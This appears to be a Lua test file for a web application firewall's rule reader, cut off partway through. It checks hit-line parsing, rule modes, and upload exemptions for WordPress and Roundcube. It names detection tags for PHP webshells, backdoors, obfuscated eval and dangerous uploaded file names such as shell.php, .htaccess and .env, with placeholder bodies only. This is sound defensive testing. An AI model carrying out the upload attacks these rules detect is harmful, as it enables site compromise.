-- Tests for the native WAF engine's reader in cfm_waf.lua (cfm-edge's
-- $cfm_waf_hits, NATIVE-WAF.md phase 1): the line's parser, whose hits count, the
-- rules on a body's bytes (401 to 405, 412, 414 to 417, 426, 431, 434 and 436 to
-- 439: what check() does with the engine's answer, the gates that stay here, the words of a
-- reason), 427 to 443, 614, and what is said of no answer.
--
-- The lines are the module's format (cfm-edge modules/cfm_waf rules.rs
-- RuleSet::line).

local logged = {}
_G.ngx = {
  now           = function() return 1000 end,
  decode_base64 = function(_) return nil end,
  log           = function(_, ...) logged[#logged + 1] = table.concat({ ... }) end,
  ERR           = 0, WARN = 1, INFO = 2,
  ctx           = {},
  var           = {},
}

package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local cfg = waf.get_config()

local SET = "0123456789ab"
local LINE = "v=1 set=" .. SET .. " done=1 416:PHP_FILE;t=raw_head;o=0;past=0"
local NONE = "v=1 set=" .. SET .. " done=1"

-- ── The parser ───────────────────────────────────────────────────────────────
do
  local p = waf.native_parse(LINE)
  check(p and p.set == SET, "set parsed")
  check(p and p.hits[416] and p.hits[416].tag == "PHP_FILE" and p.hits[416].t == "raw_head"
        and next(p.past) == nil and next(p.nr) == nil and p.any, "416 hit parsed")
  local q = waf.native_parse("v=1 set=" .. SET .. " done=1 9:X;t=header;k=x-a;o=3;past=1")
  check(q and q.past[9] and q.past[9].t == "header" and q.hits[9] == nil, "past=1 and a key: not a hit of the rule")
  check(q and q.past[9].k == "x-a" and q.past[9].o == 3, "its key and offset")
  check(p and p.hits[416].k == nil and p.hits[416].o == 0, "no key")
  -- an id may stand once on each side of the window
  q = waf.native_parse(NONE .. " 9:IN;t=raw;o=3;past=0 9:FAR;t=raw;o=40000;past=1")
  check(q and q.hits[9].tag == "IN" and q.past[9].tag == "FAR", "one hit inside, one past")
  -- nr=: the rules not reported, first after done=1
  q = waf.native_parse(NONE .. " nr=402")
  check(q and q.nr[402] and not q.nr[416] and next(q.hits) == nil, "nr= alone")
  q = waf.native_parse(NONE .. " nr=402,10044 416:PHP_FILE;t=raw_head;o=0;past=0")
  check(q and q.nr[402] and q.nr[10044] and q.hits[416].tag == "PHP_FILE", "nr= and a hit")
  q = waf.native_parse(NONE)
  check(next(q.hits) == nil and q.any == false, "a done line without hits")
  check(waf.native_parse(NONE .. " nr=402").any == false and waf.native_parse(NONE .. " 9:X;t=raw;o=40000;past=1").any, "any: a hit on either side")
  for _, bad in ipairs({ "", "v=1 set=" .. SET, "v=1 set=zz done=1", "v=2 set=" .. SET .. " done=1" }) do
    check(waf.native_parse(bad) == nil, "refused: " .. bad)
  end
  -- strict: anything after done=1 that is not a hit is malformed, never a miss
  for _, bad in ipairs({ LINE .. " 416:PHP_FILE;t=raw_head;o=0;past=0", NONE .. " budget=1",
                         NONE .. " 416:php_file;t=raw_head;o=0;past=0", NONE .. " 416:PHP_FILE;o=0;past=0",
                         NONE .. " 416:PHP_FILE;t=raw_head", NONE .. " 416:PHP_FILE;t=raw_head;o=0;past=2",
                         NONE .. " 9:A;t=raw;o=1;past=1 9:B;t=raw;o=2;past=1",
                         NONE .. " nr=", NONE .. " nr=,402", NONE .. " nr=402,", NONE .. " nr=402,,416",
                         NONE .. " nr=402,402", NONE .. " nr=x", NONE .. " nr=402;416", NONE .. " nr=402 nr=416",
                         LINE .. " nr=402", NONE .. " nr=416 416:PHP_FILE;t=raw_head;o=0;past=0" }) do
    local q, why = waf.native_parse(bad)
    check(q == nil and why == "malformed", "malformed: " .. bad .. " (" .. tostring(why) .. ")")
  end
  check(waf.native_parse(nil) == nil, "nil")
end

-- ── Whose hits count, and which line ─────────────────────────────────────────
local function yes(set, _, id) return (set == SET and id == 416) and 1 or 0 end
local function every(set) return set == SET and 1 or 0 end
do
  waf._native_set_loaded(yes)
  local hits, past = waf.native_hits(waf.native_parse(LINE .. " 402:X;t=raw;o=1;past=0 416:FAR;t=raw;o=40000;past=1 426:Y;t=file;o=40001;past=1"))
  check(hits[416].tag == "PHP_FILE" and hits[402] == nil and past[416].tag == "FAR" and past[426] == nil, "only what this worker loaded")
  hits, past = waf.native_hits(waf.native_parse("v=1 set=ffffffffffff done=1 416:PHP_FILE;t=raw_head;o=0;past=0"))
  check(next(hits) == nil and next(past) == nil, "another set")
  waf._native_set_loaded(nil)
  hits, past = waf.native_hits(waf.native_parse(LINE))
  check(next(hits) == nil and next(past) == nil, "no engine")

  local real, n = string.gmatch, 0
  string.gmatch = function(s, p) if p == "%S+" then n = n + 1 end; return real(s, p) end
  ngx.var.cfm_waf_hits = LINE .. " "
  local p = waf.native_now()
  for _ = 1, 20 do check(waf.native_now() == p, "the same answer") end
  check(p.hits[416] and n == 1, "one line, parsed once: " .. n)
  string.gmatch = real
  local function why(line) ngx.var.cfm_waf_hits = line; local q, w = waf.native_now(); check(q == nil, "no answer"); return w end
  check(why(nil) == "no_line" and why("v=1 set=" .. SET) == "not_done" and why(NONE .. " x") == "malformed", "why there is none")
  ngx.var.cfm_waf_hits = LINE
  ngx.ctx.cfm_resumed_post = true
  local q, w = waf.native_now()
  check(q == nil and w == "resumed", "a resumed POST: the line describes nothing")
  ngx.ctx.cfm_waf_replay = NONE
  check(waf.native_now().any == false, "a resumed POST: its own line")
  ngx.ctx.cfm_resumed_post, ngx.ctx.cfm_waf_replay = nil, nil
  local var = ngx.var
  ngx.var = setmetatable({}, { __index = function() error("no such variable") end })
  q, w = waf.native_now()
  check(q == nil and w == "no_line", "an edge without the variable")
  ngx.var = var
end

local function set_only(map)
  for k, _ in pairs(waf.get_config()) do
    if k:sub(1, 5) == "rule_" then waf.set_rule(k, "disabled") end
  end
  for k, m in pairs(map) do waf.set_rule(k, m) end
end
local MP, FORM = "multipart/form-data; boundary=b", "application/x-www-form-urlencoded"
local function upload(ct, body)
  return { uri = "/up.php", args = "", method = "POST", raw_uri = "/up.php", host = "www.example.gr",
           ip = "194.36.27.8", cookie = "", body = body,
           headers = { host = "www.example.gr", ["content-type"] = ct,
                       ["user-agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0" } }
end
local function form(parts, ct)
  local b = {}
  for _, p in ipairs(parts) do
    b[#b + 1] = "--b\r\nContent-Disposition: form-data; " .. p[1] .. "\r\n\r\n" .. p[2] .. "\r\n"
  end
  return upload(ct or MP, table.concat(b) .. "--b--\r\n")
end
-- "<id> <reason> <action>" of each hit of a request `c` whose line goes on with `line`
local function ask(line, c, var)
  if var == nil then var = NONE .. line end
  ngx.var.cfm_waf_hits = var or nil
  local n = #logged
  local _, reason, _, action, hits = waf.check(c)
  local out = {}
  for _, h in ipairs(hits or {}) do out[#out + 1] = h.waf_rule_id .. " " .. h.reason .. " " .. h.action end
  local seen = ""
  for i = n + 1, #logged do if logged[i]:find(" evidence rule=", 1, true) then seen = logged[i] end end
  return table.concat(out, "; "), seen, reason, action
end
local function at(id, tag, more, past) return (" %d:%s;t=raw;%so=%d;past=%d"):format(id, tag, more or "", past and 40020 or 0, past and 1 or 0) end

-- ── The rules on a body's bytes ─────────────────────────────────────────────
local MODES, native_req = require("cfm_waf_modes"), require("cfm_waf_native_request")
waf._native_set_loaded(every)
-- the tag, what the reason is; `form`: not on a page whose uploads are PHP by design
local BODY = {
  { 401, "UPLOAD_FNAME_PHP", "WAF_UPLOAD_FNAME:UPLOAD_FNAME:php", MP, true },
  { 402, "UPLOAD_PHP_TAG", "WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG", MP, true },
  { 403, "OBFUSCATED_4100", "WAF_UPLOAD_OBFUSCATION:OBFUSCATED:ATOB+EVAL:score=5", MP, true },
  { 404, "RAW_EVAL", "WAF_PHP_WEBSHELL_BODY:RAW_EVAL", FORM, true },
  { 405, "OBFUSCATED_8003", "WAF_SCRIPT_OBFUSCATION:OBFUSCATED:LONG_B64+B64_600+HEX_STORM:score=5", FORM, false },
  { 412, "POLYGLOT_PHP", "WAF_UPLOAD_CONTENT:POLYGLOT_PHP", MP, false },
  { 415, "UPLOAD_PHP_TAG_DEEP", "WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG_DEEP:-", MP, true },
  { 416, "PHP_FILE", "WAF_PHP_WEBSHELL_BODY:BODY_IS_PHP_FILE_FORM", FORM, false },
  { 417, "RAW_EVAL", "WAF_PHP_WEBSHELL_BODY:DEEP_RAW_EVAL", FORM, true },
  { 426, "WHOLE_JSP_TAG", "WAF_UPLOAD_CONTENT:WHOLE_JSP_TAG", MP, true },
  { 431, "CHAR_POOL_BUILDER", "WAF_BACKDOOR:CHAR_POOL_BUILDER", FORM, true },
  { 434, "SG_GET_CALL", "WAF_BACKDOOR:SG_GET_CALL", FORM, true },
  { 436, "DECODE_CHAIN", "WAF_BACKDOOR:DECODE_CHAIN", FORM, true },
  { 437, "JS_HEX_OPENER", "WAF_BACKDOOR:JS_HEX_OPENER", FORM, false },
  { 438, "B64_PHP_OPENER", "WAF_BACKDOOR:B64_PHP_OPENER", FORM, false },
  { 439, "NUMERIC_XOR_OBFUSCATION", "WAF_BACKDOOR:NUMERIC_XOR_OBFUSCATION", FORM, true },
  { 446, "EXPR", "WAF_SSTI_BODY:EXPR", FORM, true },
}
local ASSET = "option=com_sppagebuilder&task=asset.uploadCustomIcon"
local WHOLE = { [427] = true, [428] = true, [441] = true, [442] = true, [443] = true, [444] = true, [614] = true } -- cases of their own, below
do
  local n, on = 1, {} -- 414 apart, below
  for _, r in ipairs(BODY) do n = n + 1; on[MODES[r[1]].name] = MODES[r[1]].mode end
  for id in pairs(MODES) do if not native_req.RULES[id] and not WHOLE[id] then n = n - 1 end end
  check(n == 0, "each rule of a body's bytes is here: " .. n .. " more or fewer")
  set_only(on)
  for _, r in ipairs(BODY) do
    local id, tag, want, ct, spared = unpack(r)
    local shipped, L = MODES[id].mode, at(id, tag)
    local function c(more) local q = upload(ct, "a=1"); for k, v in pairs(more or {}) do q[k] = v end return q end
    check(ask(L, c()) == id .. " " .. want .. " " .. shipped, id .. ": " .. ask(L, c()))
    check(ask("", c()) == "" and ask(" nr=" .. id, c()) == "" and ask(nil, c(), false) == "", id .. ": clean, not reported, no line")
    check(ask(at(id, tag, nil, true), c()) == (id == 426 and "426 " .. want .. "_PAST logonly" or ""), id .. ": a match past the first 32 KB")
    check(ask(L, c({ body = "" })) == "", id .. ": no body read")
    check(ask(L, c({ skip_rule_ids = { [id] = true } })) == "", id .. ": excluded")
    check(ask(L, c({ critical_only = true })) == "", id .. ": the site's owner switched the WAF off")
    check(ask(L, c({ method = "PUT" })) == (id == 416 and "416 " .. want .. " block" or ""), id .. ": a PUT")
    check(ask(L, c({ method = "GET" })) == "", id .. ": a GET")
    check((ask(L, c({ uri = "/wp-admin/update.php", args = "action=upload-plugin" })) == "") == (spared or id == 437 or id == 438),
      id .. ": a plugin's upload")
    for _, uri in ipairs({ "/wp-json/code-snippets/v1/snippets", "/wp-json/string-locator/v1/save" }) do
      check((ask(L, c({ uri = uri })) == "") == spared, id .. ": " .. uri .. " saves code")
    end
    ngx.ctx.cfm_resumed_post = true
    check(ask(L, c()) == "", id .. ": the line of the GET that carries a replayed POST")
    ngx.ctx.cfm_waf_replay = NONE .. L
    check(ask("", c()) == id .. " " .. want .. " " .. shipped, id .. ": the replayed POST's own")
    ngx.ctx.cfm_resumed_post, ngx.ctx.cfm_waf_replay = nil, nil
    -- the node's mode: 416's multipart leg and 426's evidence have cases of their own
    for _, mode in ipairs({ "logonly", "challenge", "block" }) do
      waf.set_rule(MODES[id].name, mode)
      check(ask(L, c()) == id .. " " .. want .. " " .. mode, id .. " at " .. mode .. ": " .. ask(L, c()))
    end
    waf.set_rule(MODES[id].name, "disabled")
    check(ask(L, c()) == "", id .. ": disabled")
    waf.set_rule(MODES[id].name, shipped)
  end
  -- a rule that this worker's set did not load
  waf._native_set_loaded(yes)
  check(ask(at(402, "UPLOAD_PHP_TAG"), upload(MP, "a=1")) == "" and ask(at(416, "PHP_FILE"), upload(FORM, "a=1")) ~= "", "not loaded")
  waf._native_set_loaded(every)

  -- 414: every upload's zips are read, and it means something where no zip has PHP
  set_only({ rule_upload_archive_php = "block" })
  local c = upload(MP, "a=1")
  check(ask(at(414, "ZIP_PHP"), c) == "", "414: a plugin, a backup")
  c.args = ASSET
  check(ask(at(414, "ZIP_PHP"), c) == "414 WAF_UPLOAD_FNAME:ZIP_PHP block", "414 on a media page: " .. ask(at(414, "ZIP_PHP"), c))
end

-- ── Who has the headline, and what each says ─────────────────────────────────
do
  local on = {}
  for id, m in pairs(MODES) do if not WHOLE[id] then on[m.name] = m.mode end end
  set_only(on)
  local c = upload(MP, "a=1")
  -- the held ones wait for the armed: 402 of all these
  local L = ""
  for _, r in ipairs(BODY) do if r[1] ~= 401 and r[1] ~= 416 then L = L .. at(r[1], r[2]) end end
  local all_hits, _, reason, action = ask(L, c)
  check(reason == "WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG" and action == "block", "402's headline: " .. tostring(reason))
  check(all_hits:find("404 WAF_PHP_WEBSHELL_BODY:RAW_EVAL block", 1, true), "404's held block beside it: " .. all_hits)
  check(select(3, ask(at(415, "UPLOAD_PHP_TAG_DEEP") .. at(416, "PHP_FILE"), c)) == "WAF_PHP_WEBSHELL_BODY:BODY_IS_PHP_FILE_MULTIPART", "415 is held, 416 is not")
  -- 417 is 404's score over the whole body: one of them says it
  c = upload(FORM, "a=1")
  local both = at(404, "RAW_EVAL") .. at(417, "RAW_EVAL")
  check(ask(both, c) == "404 WAF_PHP_WEBSHELL_BODY:RAW_EVAL block", "404 and 417: " .. ask(both, c))
  waf.set_rule("rule_php_webshell_body", "disabled")
  check(ask(both, c) == "417 WAF_PHP_WEBSHELL_BODY:DEEP_RAW_EVAL block", "404 off: " .. ask(both, c))
  waf.set_rule("rule_php_webshell_body", "block")
  c.skip_rule_ids = { [404] = true }
  check(ask(both, c) == "", "404 excluded takes its hit with it")
  -- 404 for somebody logged in at wp-admin
  c = upload(FORM, "a=1"); c.uri = "/wp-admin/admin-ajax.php"
  check(ask(at(404, "RAW_EVAL"), c) == "404 WAF_PHP_WEBSHELL_BODY:RAW_EVAL block", "404 in wp-admin")
  c.cookie = "a=1; wordpress_logged_in_x=1"
  check(ask(at(404, "RAW_EVAL"), c) == "404 WAF_PHP_WEBSHELL_BODY:RAW_EVAL challenge_v2", "404 in wp-admin, logged in")
  waf.set_rule("rule_php_webshell_body", "logonly")
  check(ask(at(404, "RAW_EVAL"), c) == "404 WAF_PHP_WEBSHELL_BODY:RAW_EVAL logonly", "never above the node's mode")
  waf.set_rule("rule_php_webshell_body", "block")
  -- 439 comes last: a member who passed the challenge posts the mathematics
  local h, _, r = ask(at(439, "NUMERIC_XOR_OBFUSCATION") .. at(431, "CHAR_POOL_BUILDER"), upload(FORM, "a=1"))
  check(r == "WAF_BACKDOOR:CHAR_POOL_BUILDER" and h:find("; 439 ", 1, true), "439 behind another challenge: " .. h)

  -- 416: the class of the Content-Type is this file's, the multipart leg has a mode of
  -- its own (cfm_waf_416_multipart_test.lua)
  local function php(ct, more) local q = upload(ct, "a=1"); for k, v in pairs(more or {}) do q[k] = v end return (ask(at(416, "GIF_POLYGLOT"), q)) end
  for ct, class in pairs({ [""] = "NONE", ["application/octet-stream; x=multipart/"] = "OCTET", ["text/plain"] = "TEXT", ["application/json"] = "JSON",
                           ["text/xml"] = "XML", ["image/png"] = "OTHER", ["multipart/mixed; boundary=x"] = "MULTIPART" }) do
    check(php(ct) == "416 WAF_PHP_WEBSHELL_BODY:BODY_IS_GIF_POLYGLOT_" .. class .. " block", class .. ": " .. php(ct))
  end
  waf.set_rule("rule_php_file_body", "logonly")
  check(php("multipart/mixed"):find("_MULTIPART logonly$"), "the leg is never above the rule")
  waf.set_rule("rule_php_file_body", "block")
  local dav = { method = "PUT", uri = "/remote.php/dav/files/a/x.php" }
  check(php("", dav) == "", "416: a WebDAV client's own file")
  dav.method = "POST"
  check(php("", dav) ~= "", "416: a POST there is none")

  -- 437 and 438: /wp-admin/ has editors, its two pages without a login are logged
  local HEX, B64 = at(437, "JS_HEX_OPENER"), at(438, "B64_PHP_OPENER")
  local function opener(line, uri) local q = upload(FORM, "a=1"); q.uri = uri or "/x.php"; return (ask(line, q)) end
  check(opener(B64 .. HEX) == "438 WAF_BACKDOOR:B64_PHP_OPENER block", "a body with both: " .. opener(B64 .. HEX))
  check(opener(HEX) == "437 WAF_BACKDOOR:JS_HEX_OPENER challenge_v2", "437")
  check(opener(B64 .. HEX, "/wp-admin/admin.php") == "", "/wp-admin/")
  for _, uri in ipairs({ "/wp-admin/admin-ajax.php", "/wp-admin/admin-post.php" }) do
    check(opener(B64, uri) == "438 WAF_BACKDOOR:B64_PHP_OPENER logonly" and opener(HEX, uri) == "", uri .. ": " .. opener(B64, uri))
    check(opener(B64 .. HEX, uri) == "438 WAF_BACKDOOR:B64_PHP_OPENER logonly", uri .. ", both")
  end
  waf.set_rule("rule_php_encoded_opener_b64", "disabled")
  check(opener(B64 .. HEX) == "" and opener(HEX) ~= "", "438 off: a body with both is still its")
  waf.set_rule("rule_php_encoded_opener_b64", "block")
end

-- ── 415: a short tag that only chance put there ──────────────────────────────
do
  set_only({ rule_upload_content_deep = "block" })
  local CHANCE, DEEP = at(415, "UPLOAD_PHP_TAG_CHANCE", "k=f;"), at(415, "UPLOAD_PHP_TAG_DEEP", "k=f;")
  local FILE = 'name="f"; filename="a.JPG"'
  local function roundcube(c)
    c.host, c.raw_uri, c.args = "webmail.example.gr", "/cpsess1/3rdparty/roundcube/?_action=upload", "_action=upload"
    return c
  end
  local function hits(line, c) return (ask(line, c)) end
  local BLOCK = "415 WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG_DEEP:"
  local one = { { FILE, "x" } }
  check(hits(CHANCE, form(one)):find(BLOCK, 1, true), "it counts: " .. hits(CHANCE, form(one)))
  check(hits(CHANCE, roundcube(form(one))) == "", "not in Roundcube")
  check(hits(DEEP, roundcube(form(one))) ~= "" and hits(at(415, "UPLOAD_JSP_TAG_DEEP"), roundcube(form(one))) ~= "", "code does")
  for what, f in pairs({
    ["another host"] = function(c) c.host = "www.example.gr" end,
    ["another path"] = function(c) c.raw_uri = "/cpsess1/3rdparty/roundcubex/" end,
    ["a decoded path"] = function(c) c.raw_uri = "/cpsess1/3rdparty/roundcube/%2e%2e/x.php" end,
    ["a dot segment"] = function(c) c.raw_uri = "/cpsess1/3rdparty/roundcube/../../x.php" end,
    ["no raw path"] = function(c) c.raw_uri = nil end,
    ["another action"] = function(c) c.args = "_action=uploads" end,
  }) do
    local c = roundcube(form(one)); f(c)
    check(hits(CHANCE, c) ~= "", "Roundcube, " .. what)
  end
  -- WordPress's media upload: every file of it has a media extension
  local function media(names, f)
    local p = { { 'name="_wpnonce"', "1" } }
    for i, n in ipairs(names) do p[#p + 1] = { 'name="' .. (f == "g" and i == 2 and f or "async-upload") .. '"; filename="' .. n .. '"', "x" } end
    local c = form(p)
    c.uri, c.raw_uri = "/wp-admin/async-upload.php", "/wp-admin/async-upload.php"
    c.headers["cookie"] = "wordpress_logged_in_x=1"
    if type(f) == "function" then f(c) end
    return c
  end
  check(hits(CHANCE, media({ "a.jpg" })) == "" and hits(CHANCE, media({ "a.jpg", "b.WEBP" })) == "", "media files")
  check(hits(CHANCE, media({ "a.jpg" }, function(c) c.raw_uri = "/blog/wp-admin/async-upload.php?x" end)) == "", "in a directory")
  check(hits(DEEP, media({ "a.jpg" })) ~= "", "media files with code")
  local AU = "/wp-admin/async-upload.php"
  for _, u in ipairs({ AU .. "?rest_route=/x/v1/up", "/blog" .. AU .. "?a=b&rest.route=x", AU .. "/x.php", AU .. "x", "/a/b/c" .. AU, "/a~b" .. AU }) do
    check(hits(CHANCE, media({ "a.jpg" }, function(c) c.raw_uri = u end)) ~= "", "not WordPress's page: " .. u)
  end
  local function field(c, from, to) c.body = c.body:gsub('name="' .. from .. '"; filename', 'name="' .. to .. '"; filename'); return c end
  check(hits(CHANCE, field(media({ "a.jpg" }), "async%-upload", "file")) ~= "", "the other page's field")
  check(hits(CHANCE, field(media({ "a.jpg" }), "async%-upload", "async-upload[]")) ~= "", "an array of files")
  check(hits(CHANCE, media({ "a.jpg" }, function(c) c.body = c.body:gsub("%-%-b%-%-", '--b\r\nContent-Disposition: form-data; name="rest_route"\r\n\r\n/x\r\n--b--') end)) ~= "", "another route in the form")
  check(hits(CHANCE, media({ "a.jpg" }, function(c) c.body = c.body:gsub('name="async%-upload"; ', "") end)) ~= "", "a file with no field")
  for what, c in pairs({
    ["another extension"] = media({ "a.php" }), ["a file in another field"] = media({ "a.jpg", "b.jpg" }, "g"), ["none"] = media({ "a" }), ["one of two"] = media({ "a.jpg", "b.xyz" }), ["no file"] = media({}),
    ["no login"] = media({ "a.jpg" }, function(c) c.headers["cookie"] = nil end),
    ["another page"] = media({ "a.jpg" }, function(c) c.raw_uri = "/wp-admin/admin-ajax.php" end),
    ["no nonce"] = media({ "a.jpg" }, function(c) c.body = c.body:gsub("_wpnonce", "nonce") end),
  }) do check(hits(CHANCE, c) ~= "", "WordPress, " .. what) end
  -- WordPress's REST route, and the one that takes the small sizes the browser made of an image (7.1):
  -- the file first, then its fields, as the block editor and the media library send them
  local function rest(path, f, names, fields)
    local p = {}
    for i, n in ipairs(names or { "a.webp" }) do p[#p + 1] = { 'name="' .. (f == "g" and i == 2 and f or "file") .. '"; filename="' .. n .. '"', "x" } end
    for _, n in ipairs(fields or { "image_size", "convert_format" }) do p[#p + 1] = { 'name="' .. n .. '"', "medium" } end
    local c = form(p)
    c.uri, c.raw_uri = path:match("^[^?]*"), path
    c.headers["cookie"], c.headers["x-wp-nonce"] = "wordpress_logged_in_x=1", "0a1b2c3d4e"
    if type(f) == "function" then f(c) end
    return c
  end
  local SIDE, DIRS = "/wp-json/wp/v2/media/2059/sideload", "/one/two_wp"
  for _, u in ipairs({ SIDE, SIDE .. "?_locale=user", DIRS .. SIDE .. "?_locale=user", "/wp-json/wp/v2/media", "/a/c-d/wp-json/wp/v2/media?_locale=user&_fields=id,link" }) do
    check(hits(CHANCE, rest(u)) == "", "WordPress REST, " .. u)
    check(hits(DEEP, rest(u)) ~= "", "WordPress REST with code, " .. u)
  end
  check(hits(CHANCE, media({ "a.jpg" }, function(c) c.raw_uri = DIRS .. "/wp-admin/async-upload.php" end)) == "", "two directories down")
  check(hits(CHANCE, rest(SIDE, nil, nil, { "image_size[0]", "image_size[1]" })) == "", "several sizes")
  check(hits(CHANCE, rest(SIDE, function(c) c.body = c.body:gsub("\r\n%-%-.*$", ("y"):rep(40)) end)) == "", "a file longer than what is read")
  for _, u in ipairs({ "/wp-json/wp/v2/media/2059", "/wp-json/wp/v2/media/2059/sideload/", "/wp-json/wp/v2/media/2059/finalize", "/wp-json/wp/v2/media/2059/edit", "/wp-json/wp/v2/media/", "/wp-json/wp/v2/media//sideload", "/wp-json/wp/v2/media/a/sideload", "/wp-json/wp/v2/mediax",
    "/wp-json/x/v1/media", "/x.php" .. SIDE, "/index.php" .. SIDE, "/a/b/c" .. SIDE, "/wp-x/y.php" .. SIDE, "/wp-x" .. SIDE .. "x", "/" .. SIDE, "/a/.." .. SIDE, "/%61" .. SIDE, "/wp-json/wp/v2/media/%32/sideload",
    SIDE .. "?rest_route=/x/v1/up", SIDE .. "?_locale=user&rest_route=x", SIDE .. "?rest.route=x", SIDE .. "?rest+route=x", SIDE .. "?rest%5Froute=x",
    SIDE .. "?rest[route=x", SIDE .. "?rest_route[]=x", SIDE .. "?REST_ROUTE=x", SIDE .. "?a=b&%72est.route=x" }) do
    check(hits(CHANCE, rest(u)) ~= "", "not WordPress's REST route: " .. u)
  end
  for _, n in ipairs({ "rest_route", "rest.route", "rest route", "rest[route", "rest_route[]", " rest_route" }) do
    check(hits(CHANCE, rest(SIDE, nil, nil, { "image_size", n })) ~= "", "another route in the body: " .. n)
  end
  for what, c in pairs({
    ["another extension"] = rest(SIDE, nil, { "a.php" }), ["one of two"] = rest(SIDE, nil, { "a.webp", "b.phtml" }), ["no file"] = rest(SIDE, nil, {}),
    ["no login"] = rest(SIDE, function(c) c.headers["cookie"] = "wordpress_test_cookie=1" end),
    ["a file in another field"] = rest(SIDE, "g", { "a.webp", "b.webp" }),
    ["a text field of that name"] = rest(SIDE, function(c) c.body = c.body:gsub('name="file"', 'name="up"') end, nil, { "file" }),
    ["the other page's field"] = rest(SIDE, function(c) c.body = c.body:gsub('name="file"', 'name="async-upload"') end),
    ["an array of files"] = rest(SIDE, function(c) c.body = c.body:gsub('name="file"', 'name="file[]"') end),
    ["first a file elsewhere"] = rest(SIDE, function(c) c.body = c.body:gsub('name="file"', 'name="up"', 1) end, { "a.webp", "b.webp" }),
    ["another case"] = rest(SIDE, function(c) c.body = c.body:gsub('name="file"', 'name="FILE"') end),
    ["a nonce and more"] = rest(SIDE, function(c) c.headers["x-wp-nonce"] = "0a1b2c3d4e, x" end),
    ["more and a nonce"] = rest(SIDE, function(c) c.headers["x-wp-nonce"] = "x 0a1b2c3d4e" end), ["no nonce"] = rest(SIDE, function(c) c.headers["x-wp-nonce"] = nil end),
    ["no such nonce"] = rest(SIDE, function(c) c.headers["x-wp-nonce"] = "x y" end),
    ["another field"] = rest(SIDE, function(c) c.body = c.body:gsub('name="file"', 'name="files"') end),
  }) do check(hits(CHANCE, c) ~= "", "WordPress REST, " .. what) end
end

-- ── What a reason names of the upload, which the engine's tag does not ────────
do
  local words = require("cfm_waf_detectors").upload_hit_words
  local function name(tag, parts, h) local c = type(parts) == "string" and upload(MP, parts) or form(parts); return words({ tag = tag, o = h or 0 }, c.body, c.headers) end
  local function file(n) return { { 'name="f"; filename="' .. n .. '"', "x" } } end
  for _, t in ipairs({
    { "UPLOAD_FNAME_PHP", file("shell.php"), "UPLOAD_FNAME:php:shell.php" },
    { "UPLOAD_FNAME_PHP", file("a.PHP5.jpg"), "UPLOAD_FNAME:php:a.PHP5.jpg" },
    { "UPLOAD_FNAME_PHTML", file("a.phtm"), "UPLOAD_FNAME:phtml:a.phtm" },
    { "UPLOAD_FNAME_ASP", file("a.aspx"), "UPLOAD_FNAME:asp:a.aspx" },
    { "UPLOAD_FNAME_HTACCESS", file("x/.htaccess"), "UPLOAD_FNAME:.htaccess:x/.htaccess" },
    { "UPLOAD_FNAME_USER_INI", file(".user.ini"), "UPLOAD_FNAME:user.ini:.user.ini" },
    { "UPLOAD_FNAME_WEB_CONFIG", file("web.config"), "UPLOAD_FNAME:web.config:web.config" },
    { "UPLOAD_FNAME_ENV", file("%2eenv"), "UPLOAD_FNAME:.env:%2eenv" },
    { "UPLOAD_FNAME_PHP", { { 'name="a"; filename="photo.phpinfo.jpg"', "x" }, { "name='b'; FileName='b.php'", "x" } }, "UPLOAD_FNAME:php:b.php" },
    { "UPLOAD_FNAME_PHP", { { "name=b; filename=b.php", "x" } }, "UPLOAD_FNAME:php:b.php" },
    { "UPLOAD_FNAME_PHP", { { "name=\"b\"; filename*=UTF-8''b%2ephp", "x" } }, "UPLOAD_FNAME:php:UTF-8''b%2ephp" },
    { "UPLOAD_FNAME_PHP", { { 'name="b"; filename="b.p\r\nhp"', "x" } }, "UPLOAD_FNAME:php:b.php" },
    { "UPLOAD_FNAME_PHP", file(("x"):rep(80) .. ".php"), "UPLOAD_FNAME:php:" .. ("x"):rep(64) },
    { "UPLOAD_FNAME_PHP", file("a.jpg"), "UPLOAD_FNAME:php" },
    { "ZIP_PHP", file("a.zip"), "ZIP_PHP" },
    { "ZIP_PHP", "PK\1\2" .. ("\0"):rep(24) .. "\9\0" .. ("\0"):rep(16) .. "a/B.php56", "ZIP_PHP:a/b.php56" },
    { "ZIP_USERINI", "PK\3\4" .. ("\0"):rep(22) .. "\5\0\0\0a.phpPK\3\4" .. ("\0"):rep(22) .. "\9\0\0\0.user.ini", "ZIP_USERINI:.user.ini" },
    { "ZIP_PHP", "PK\3\4" .. ("\0"):rep(22) .. "\255\255\0\0a.php", "ZIP_PHP" },
  }) do
    local got = name(t[1], t[2])
    check(got == t[3], t[1] .. ": " .. got .. ", not " .. t[3])
  end
  -- 415: the extension of the file that the offset is in
  local two = { { 'name="a"; filename="a.PNG"', "xx" }, { 'name="t"', "yy" }, { 'name="b"; filename="b.longextension"', "zz" }, { 'name="c"; filename="c"', "qq" } }
  local b = form(two).body
  local function ext(what) return name("UPLOAD_PHP_TAG_CHANCE", two, b:find(what, 1, true) - 1) end
  check(ext("xx") == "UPLOAD_PHP_TAG_DEEP:png" and ext("zz") == "UPLOAD_PHP_TAG_DEEP:longexte" and ext("qq") == "UPLOAD_PHP_TAG_DEEP:none", "415: " .. ext("zz"))
  check(ext("yy") == "UPLOAD_PHP_TAG_DEEP:-", "415: not in a file: " .. ext("yy"))
  -- on a hit only, and never long: many headers, many names
  local t0 = os.clock()
  name("ZIP_PHP", ("PK\3\4" .. ("\0"):rep(22) .. "\0\2\0\0"):rep(1000))
  name("UPLOAD_FNAME_PHP", ('filename="a.jpg"\r\n'):rep(1700))
  name("UPLOAD_FNAME_PHP", "filename" .. (" "):rep(32000))
  check(os.clock() - t0 < 0.1, ("the names took %.0f ms"):format((os.clock() - t0) * 1000))
end

-- ── Rule 426: an uploaded file read whole ────────────────────────────────────
do
  check(MODES[426].mode == "logonly", "426 ships logonly")
  set_only({ rule_upload_content_whole = "logonly", rule_upload_content = "block" })
  local c = form({ { 'name="f"; filename="a.PNG"', "hello" } })
  local at_o = c.body:find("hello", 1, true)
  local IN = " 426:WHOLE_JSP_TAG;t=file;k=f;o=" .. at_o .. ";past=0"
